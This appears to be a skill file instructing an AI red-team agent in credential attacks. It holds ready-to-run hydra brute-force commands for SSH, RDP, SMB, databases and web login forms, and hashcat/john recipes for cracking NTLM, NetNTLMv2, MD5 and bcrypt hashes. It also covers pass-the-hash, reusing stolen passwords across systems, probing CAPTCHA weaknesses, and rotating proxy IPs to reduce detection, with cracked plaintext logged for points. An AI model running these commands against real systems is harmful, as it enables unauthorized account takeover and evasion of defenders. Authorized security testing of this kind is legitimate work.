---
name: credential-attack
description: Credential testing: online weak-password auditing (hydra) and offline hash recovery (hashcat/john), covering SSH, FTP, RDP, SMB, databases, and web admin portals
whenToUse: When testing discovered login portals (web admin/SSH/FTP/RDP/SMB/MySQL/MSSQL/Redis) for weak credentials, or recovering plaintext from obtained hashes/ciphertexts
role: exploit
enabled: true
---

# Credential Testing (Online Auditing + Offline Hash Recovery)

One of the two most reliable paths to obtaining account access during authorized red-team exercises (the other being plaintext credentials from exposed configs/source).
**This skill covers credential discovery only**; once credentials are found, you must still perform a **real browser login** via skill `browser-automation` / `kimi-webbridge` to count account access (hard rule: credentials alone do not count as verified account access).

## Tools on This Machine

| Tool | Path | Version | Purpose |
| --- | --- | --- | --- |
| **hydra** | `/usr/bin/hydra` | 9.7 | Online credential auditing across 50+ protocols |
| **hashcat** | `/usr/bin/hashcat` | 7.1.2 | Offline hash recovery (GPU/CPU) |
| **john** | `/usr/sbin/john` | — | Offline recovery (auto format detection, minimal setup) |

Wordlists: `/usr/share/wordlists/` (includes `rockyou.txt`, requires gunzip), `/usr/share/seclists/Passwords/`.
**If `rockyou.txt` is not yet extracted, decompress it first**: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz` (requires privileges; otherwise use wordlists from `seclists`).

## 1. Online Credential Auditing (hydra)

### Common Syntax
```bash
hydra -L users.txt -P pass.txt <protocol>://<target>[:port] [module-args] -t <concurrency> -f -o runs/hydra-<target>.txt
```
- `-L` username wordlist / `-l` single username; `-P` password wordlist / `-p` single password
- `-t` concurrency (**default 16; never exceed 16** — most services lock accounts or ban IPs)
- `-f` stop on first valid match (prevents account lockouts)
- `-o` write output under `runs/` (required for report reproducibility)
- `-V` display each attempt (for debugging; disable in live runs)

### Protocol Examples
```bash
# SSH
hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f -o runs/hydra-ssh-10.0.0.5.txt

# RDP (Note: keep concurrency low; Windows enforces account lockouts)
hydra -L users.txt -P pass.txt rdp://10.0.0.6 -t 2 -f -o runs/hydra-rdp-10.0.0.6.txt

# SMB
hydra -L users.txt -P pass.txt smb://10.0.0.7 -t 4 -f

# FTP
hydra -L users.txt -P pass.txt ftp://10.0.0.8 -t 6 -f

# MySQL
hydra -L users.txt -P pass.txt mysql://10.0.0.9 -t 4 -f

# MSSQL
hydra -L users.txt -P pass.txt mssql://10.0.0.10 -t 4 -f

# Web form login (POST) — most common
hydra -L users.txt -P pass.txt target.example.com http-post-form \
  "/admin/login.jsp:username=^USER^&password=^PASS^:F=Invalid username or password" -t 8 -f -o runs/hydra-web-admin.txt

# Web form (custom header / HTTPS)
hydra -L users.txt -P pass.txt -s 443 -S target.example.com http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=invalid:H=Cookie: JSESSIONID=xxx" -t 8 -f
```

### Web Form Success/Failure Detection (Critical)
Format of the third `http-post-form` segment: `"<path>:<POST-body>:<failure-condition>"`. **The failure condition must be exact**, or every attempt will report as a false positive:
- `F=<failure-marker>`: response containing this string indicates **failure** (recommended, most reliable)
- `S=<success-marker>`: response containing this string indicates **success** (use when responses lack a consistent failure string)
- Send two manual requests first (wrong password vs. valid password, or compare against a nonexistent user) to **verify the marker string is unique** before running automated checks.
- If CAPTCHA / image verification / sliders are present, first check for bypassable flaws (static CAPTCHA, unverified CAPTCHA, client-side-only validation). If not bypassable, **do not force brute-force attempts** (skill `browser-automation` supports a limited number of CAPTCHA-assisted attempts); pivot to another vector.

### Wordlist Priority (Key to Saving Time)
1. **Targeted small wordlist** (highest hit rate): organization name/brand/domain/year combinations, e.g., `<OrgAbbr>@2026`, `Admin@123`, `<domain>2026`.
   Build on the fly from titles and organization info returned by `redteam_asset_query`.
2. **Default password wordlist**: vendor defaults (`admin/admin`, `tomcat/tomcat`, `weblogic/weblogic1`, `sa/sa`).
   Reference nuclei templates under `http/default-logins/` (307 templates) and **query `redteam_poc_search` first**.
3. **Common weak passwords TOP**: 10-million / top-100 lists under `/usr/share/seclists/Passwords/Common-Credentials/`.
4. Generic large wordlists (`rockyou`) come last — slow and noisy.

### Where to Find Usernames
- Web admin portals: error messages, default accounts in JS, `createBy` fields returned by APIs, login page hints, `robots.txt`, staff email prefixes;
- When directory brute-forcing reveals `/admin`, try `admin`, `administrator`, `system`, `test`, `guest` first;
- Once you obtain a single credential pair, pivot to **credential reuse** (see below) — much faster than brute-forcing.

## 2. Offline Hash Recovery (hashcat / john)

Once hashes or ciphertexts are obtained (databases, config files, `/etc/shadow`, web app DBs), process them offline. **Generates zero target traffic**, making it far safer than online auditing.

```bash
# 1) Identify hash format first
hashcat --identify hashes.txt

# 2) NTLM(Windows)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -O -w 3

# 3) NetNTLMv2 (captured via Responder)
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt

# 4) MD5 / SHA1 (web application DB)
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 100 hashes.txt /usr/share/wordlists/rockyou.txt

# 5) bcrypt(WordPress / PHP)
hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt

# 6) Rule-based expansion (multiplies wordlist coverage 10x; best ROI)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 7) Mask attack (when password policy is known, e.g., uppercase + lowercase + digits)
hashcat -m 1000 hashes.txt -a 3 '?u?l?l?l?l?d?d?d?d'
```

```bash
# john: convenient format detection; config at ~/.john/john.conf
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

**Note**: This machine may lack a GPU, making CPU-based `hashcat` slow — prioritize rules + small wordlists, or save hashes under `runs/` for later processing.
**Do not spend hours cracking hashes**; if recovery fails, authenticate directly with the hash (Pass-the-Hash; see skill `lateral-movement`).

## 3. Credential Reuse (Much Faster Than Brute-Forcing — Do This First)

Once you obtain a credential pair, **test it laterally first** rather than rushing to brute-force the next target:
1. Check existing credentials (username/password/source) via `redteam_credential_list`;
2. Try the same password across sibling systems, management consoles on other assets, SSH/RDP/SMB/databases, and VPN/bastion/ops platforms;
3. Combine username patterns (`first.last`, employee ID, email prefix) with known passwords to test other accounts on the same system;
4. Direct hash reuse: PtH / Pass-the-Key (skill `lateral-movement`).

## 4. Discipline and Guardrails (Mandatory)

1. **Query the DB first**: check `redteam_credential_list` / `redteam_asset_query` — never re-test the same portal unnecessarily (if `blocked_count>0`, inspect the reason first).
2. **Account lockout risk**: strictly rate-limit Windows (RDP/SMB) and OA/domain accounts: `-t 2` (Windows), `-t 4` (SSH/FTP), and keep wordlists under 100 entries; **stop after 5 consecutive failures on the same account** and switch accounts or targets — locking an account destroys an entry point.
3. **Abandon a target after >3 cumulative blocks** (`redteam_asset_test` `status=abandoned` + `blocked=true`).
4. **Use proxies to reduce noise**: rotate egress IPs via skill `cn-proxy-pool` for web form testing; use a `suo5` tunnel for intranet targets.
5. **Prefer `fscan` on internal networks**: delegate bulk intranet weak-password checks to skill `fscan-intranet` (covers 28 services in a single sweep).
   Reserve `hydra` for protocols not covered by `fscan` or single targets requiring fine-grained control.

## 5. Output and DB Recording (Mandatory)

1. **Log every hit immediately via `redteam_credential_add`**:
   - `username`, **store plaintext in `secret_value`** (displayed directly in the panel for immediate reuse), `source` (`weak-password`/`default-password`/`credential-reuse`/`leak`/`offline-crack`),
     `tool` (verbatim command, e.g., `hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f`), `secret_ref` (evidence file path, e.g., `runs/hydra-ssh-10.0.0.5.txt`).
2. **Record score only after verifying an actual login**: for web admin panels, log in once via `browser-automation` / `kimi-webbridge`
   (open login page → enter credentials → verify admin dashboard access → record page title/menus/current user → capture cookies and save evidence) →
   `redteam_access_add` (`method=web-login`) → `redteam_score_hit` (`web-app` 10 pts / `web-app` 20 pts,
   with `evidence` formatted as `"asset|admin tomcat/Tomcat@2024"`).
   **If login fails, record a one-line blocker note in `redteam_asset_test`'s `test` field** (uncracked hash / 2FA required / source-IP allowlist / account disabled) and do not submit a score.
3. **Account access is capped per service**: the same asset and port score only once. Obtaining admin grants full credit for that service — never stack multiple accounts on the same service for extra score.
4. Log every key action with `redteam_chain_add`: `stage_code=internet` (or `internal`),
   verbatim command in `tool`, and output summary in `result` (e.g., `ssh login to 10.0.0.5 succeeded as root/Root@123, uid=0(root)`).
5. Keep all hash files and recovery outputs under `runs/`.
